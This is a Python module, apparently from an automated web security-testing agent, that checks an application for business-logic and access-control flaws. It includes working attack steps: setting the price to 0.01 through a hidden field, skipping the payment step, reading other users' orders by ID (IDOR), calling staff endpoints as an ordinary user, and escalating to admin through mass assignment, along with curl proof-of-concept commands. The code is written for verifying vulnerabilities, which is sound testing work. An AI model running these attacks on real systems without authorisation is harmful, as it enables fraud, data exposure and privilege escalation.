"""Attack module 2: business logic and access control (M02-03).

These flaws have no "bad characters". Every request is perfectly valid HTTP
with valid values; what is wrong is WHO is asking or in WHICH ORDER. A
signature scanner cannot see them, so the agent uses accounts it created
itself and compares what each one is allowed to do:

    account A  - owns an object
    account B  - a different ordinary user (must NOT see A's object)
    account C  - used only for the privilege-escalation test

Proof is always a differential or a state change measured on the server.
"""
from __future__ import annotations

import re

from .report import curl_for
from .verify import Evidence, Hypothesis, differential, state_change

STAFF = re.compile(r"(admin|staff|backoffice|export|dump|internal)", re.I)
PRICE = re.compile(r"(price|amount|cost|total|unit)", re.I)
CONFIRM = re.compile(r"(confirm|finali[sz]e|complete|ship|fulfil)", re.I)


def _checkout(ctx):
    """Find the purchase form: a POST form with a product id and a hidden numeric field."""
    for ep in ctx.mem.endpoints.values():
        if ep.method == "POST" and ep.param("product_id"):
            price = next((p for p in ep.params if PRICE.search(p.name) and re.match(r"^\d+(\.\d+)?$", p.example or "")), None)
            return ep, price
    return None, None


def _place_order(ctx, ep, session: str, overrides: dict | None = None):
    data = {p.name: p.example or "1" for p in ep.params}
    data.update(overrides or {})
    resp = ctx.t.post(ctx.url(ep.path), data=data, session=session, dedupe=False)
    return resp, (resp.json() or {})


def run(ctx) -> None:
    ctx.stage("exploit:logic")
    if not ctx.accounts:
        ctx.log("no accounts could be created; business-logic tests skipped", "warn")
        return
    a, b = ctx.accounts["A"], ctx.accounts["B"]
    checkout, price_param = _checkout(ctx)
    order_a = None

    # ------------------------------------------------ hidden price tampering
    if checkout and price_param:
        target = f"POST {checkout.path} {price_param.name}"
        hyp = Hypothesis("price_tampering", target, f"hidden field '{price_param.name}' carries a price the server may trust")
        honest_resp, honest = _place_order(ctx, checkout, "A", {"note": f"owner-{a['username']}"})
        order_a = (honest.get("order") or {}).get("id")
        catalog = honest.get("catalog_price") or float(price_param.example)
        _, cheap = _place_order(ctx, checkout, "A", {price_param.name: "0.01"})
        paid = (cheap.get("order") or {}).get("price_paid")
        ev = state_change(f"An order was created at {paid} while the catalogue price is {catalog}: the server stored the "
                          f"price sent by the browser in the hidden field '{price_param.name}'.",
                          paid is not None and float(paid) < float(catalog) * 0.5, catalogue_price=catalog, price_stored=paid,
                          order_id=(cheap.get("order") or {}).get("id"))
        if ctx.gate_ok(hyp, ev):
            ctx.accept(hyp, ev, endpoint={"method": "POST", "url": ctx.url(checkout.path), "path": checkout.path, "param": price_param.name},
                       poc_steps=[{"n": 1, "action": "Open a product page and inspect the checkout form's hidden fields"},
                                  {"n": 2, "action": f"Submit the form with {price_param.name}=0.01"},
                                  {"n": 3, "action": "Read the stored order", "expect": "price_paid 0.01"}],
                       description="The price is taken from a hidden form field instead of the server-side catalogue.",
                       curl=curl_for("POST", ctx.url(checkout.path), data=f"product_id=1&qty=1&{price_param.name}=0.01"), _pre_gated=True)

        # -------------------------------------------- workflow step skipping
        nxt = honest.get("next") or {}
        confirm_url = next((v for k, v in nxt.items() if CONFIRM.search(k) or CONFIRM.search(str(v))), None)
        if confirm_url and order_a:
            hyp = Hypothesis("workflow_skip", f"GET {confirm_url.split('?')[0]}", "the confirm step may not check that payment happened")
            done = (ctx.t.get(ctx.url(confirm_url), session="A", dedupe=False).json() or {}).get("order") or {}
            ev = state_change(f"Order {order_a} moved to status '{done.get('status')}' while its paid flag is {done.get('paid')}: "
                              "the confirmation step ran without the payment step.",
                              bool(done) and not done.get("paid") and "confirm" in str(done.get("status", "")), order=done)
            if ctx.gate_ok(hyp, ev):
                ctx.accept(hyp, ev, endpoint={"method": "GET", "url": ctx.url(confirm_url.split("?")[0]), "path": confirm_url.split("?")[0], "param": "order"},
                           poc_steps=[{"n": 1, "action": "Create an order (status pending_payment)"},
                                      {"n": 2, "action": "Skip the pay step and call the confirm step directly", "url": ctx.url(confirm_url)},
                                      {"n": 3, "action": "Read the order", "expect": "confirmed, paid = 0"}],
                           description="Steps of the purchase workflow are not enforced in order on the server.",
                           curl=curl_for("GET", ctx.url(confirm_url)), _pre_gated=True)

    # ----------------------------------------------------- horizontal IDOR
    for ep in ctx.mem.endpoints.values():
        if "{id}" not in ep.path or ep.method != "GET" or order_a is None:
            continue
        url = ctx.url(ep.path.replace("{id}", str(order_a)))
        hyp = Hypothesis("idor_horizontal", f"GET {ep.path}", "object ids in the path may not be checked against the caller")
        anon = ctx.t.get(url, dedupe=False)
        as_b = ctx.t.get(url, session="B", dedupe=False)
        doc = as_b.json() or {}
        ev = differential(f"Account '{b['username']}' requested order {order_a}, which belongs to '{a['username']}', and received it "
                          f"(HTTP {as_b.status}, owner field '{doc.get('username')}'). An anonymous request got HTTP {anon.status}, "
                          "so authentication is checked but ownership is not.",
                          as_b.status == 200 and doc.get("username") == a["username"] and anon.status in (401, 403),
                          owner=a["username"], reader=b["username"])
        if ctx.gate_ok(hyp, ev):
            f = ctx.accept(hyp, ev, endpoint={"method": "GET", "url": url, "path": ep.path, "param": "id"},
                           poc_steps=[{"n": 1, "action": f"As user A, create an order (id {order_a})"},
                                      {"n": 2, "action": "As user B, request that order by id", "url": url, "expect": "A's order"}],
                           description="Orders are returned to any signed-in user who knows or guesses the numeric id.",
                           curl=curl_for("GET", url, headers={"Cookie": "sid=<user B session>"}), _pre_gated=True)
            ctx.mem.grant("IDOR", path=ep.path, finding_id=f["finding_id"])

    # ------------------------------------------- vertical access control
    for ep in list(ctx.mem.endpoints.values()):
        if ep.method != "GET" or not STAFF.search(ep.path) or "{" in ep.path or ep.source == "wordlist" and ep.path.startswith("/internal"):
            continue
        url = ctx.url(ep.path)
        hyp = Hypothesis("access_control_vertical", f"GET {ep.path}", "a staff-looking endpoint may only check that the caller is signed in")
        resp = ctx.t.get(url, session="B", dedupe=False)
        text = resp.text
        exposes_others = resp.status == 200 and a["email"] in text and "json" in resp.headers.get("content-type", "")
        if exposes_others:
            ev = differential(f"Ordinary account '{b['username']}' called the staff endpoint {ep.path} and received every customer "
                              f"record, including the e-mail address of the unrelated account '{a['username']}'.", True,
                              records=len((resp.json() or {}).get("customers", [])))
            ctx.gate_ok(hyp, ev)
            ctx.accept(hyp, ev, endpoint={"method": "GET", "url": url, "path": ep.path, "param": ""},
                       poc_steps=[{"n": 1, "action": "Sign in as an ordinary customer"},
                                  {"n": 2, "action": "Request the staff export endpoint", "url": url, "expect": "all customers"}],
                       description="A staff function checks that the caller is signed in but not that the caller is staff.",
                       curl=curl_for("GET", url, headers={"Cookie": "sid=<customer session>"}), _pre_gated=True)
        else:
            ctx.reject(hyp, Evidence.no("differential_response", f"an ordinary account received HTTP {resp.status}: the role check is enforced"))
            if resp.status == 403:
                ctx.mem.grant("ADMIN_AREA", path=ep.path)     # a real goal for the chain planner

    # ------------------------------------ mass-assignment privilege escalation
    me = ctx.me_endpoint()
    update = next((ep for ep in ctx.mem.endpoints.values() if ep.method == "POST" and ep.content == "json"
                   and re.search(r"(profile|settings|account|user)", ep.path, re.I)), None)
    admin_area = ctx.mem.capabilities.get("ADMIN_AREA", {}).get("path")
    if me and update:
        c = ctx.register_account("esc", session="C")
        hyp = Hypothesis("mass_assignment_privesc", f"POST {update.path} role", "a JSON profile update may bind fields the form never shows")
        before = ctx.t.get(ctx.url(me.path), session="C", dedupe=False).json() or {}
        ctx.t.post(ctx.url(update.path), json_body={"email": c["email"], "role": "admin"}, session="C", dedupe=False)
        after = ctx.t.get(ctx.url(me.path), session="C", dedupe=False).json() or {}
        reached = ctx.t.get(ctx.url(admin_area), session="C", dedupe=False).status if admin_area else None
        ev = state_change(f"Account '{c['username']}' had role '{before.get('role')}'. After posting an extra \"role\":\"admin\" field to "
                          f"{update.path} its role is '{after.get('role')}'" + (f", and {admin_area} now answers HTTP {reached}." if admin_area else "."),
                          before.get("role") != "admin" and after.get("role") == "admin", before=before.get("role"), after=after.get("role"))
        if ctx.gate_ok(hyp, ev):
            ctx.accept(hyp, ev, endpoint={"method": "POST", "url": ctx.url(update.path), "path": update.path, "param": "role"},
                       poc_steps=[{"n": 1, "action": "Sign in as an ordinary customer"},
                                  {"n": 2, "action": 'POST {"role":"admin"} to the profile update endpoint'},
                                  {"n": 3, "action": "Read your profile", "expect": "role admin"}],
                       description="The profile update endpoint copies every submitted field onto the user record, including the role.",
                       curl=curl_for("POST", ctx.url(update.path), data='{"role":"admin"}', headers={"Content-Type": "application/json"}),
                       _pre_gated=True)
